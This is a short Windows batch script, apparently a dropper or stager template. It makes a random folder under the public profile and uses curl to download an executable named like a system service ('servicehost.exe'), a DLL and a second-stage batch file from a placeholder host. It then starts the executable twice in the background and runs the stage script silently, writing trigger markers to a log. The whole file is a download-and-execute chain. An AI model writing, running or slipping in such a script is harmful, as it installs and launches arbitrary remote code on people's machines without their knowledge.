@echo off
setlocal
for /f %%G in ('powershell -NoProfile -Command "New-Guid"') do set "D=%PUBLIC%\agent\run_%%G"
set "PT=%D%\pt"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul
curl.exe -f -sS --max-time 45 --retry 2 --retry-delay 1 -o "%D%\servicehost.exe" "http://example.invalid/servicehost.exe"
curl.exe -f -sS --max-time 45 --retry 2 --retry-delay 1 -o "%D%\helper.dll" "http://example.invalid/helper.dll"
curl.exe -f -sS --max-time 45 --retry 2 --retry-delay 1 -o "%D%\pure.bat" "http://example.invalid/stage.bat"
>>"%D%\fires.log" echo EXAMPLE_1
start "" /b "%D%\servicehost.exe"
>>"%D%\fires.log" echo EXAMPLE_2
start "" /b "%D%\servicehost.exe"
>>"%D%\fires.log" echo PURE_1
start "" /b cmd.exe /c "set TEMP=%PT%&set TMP=%PT%&call %D%\pure.bat"
endlocal
exit /b
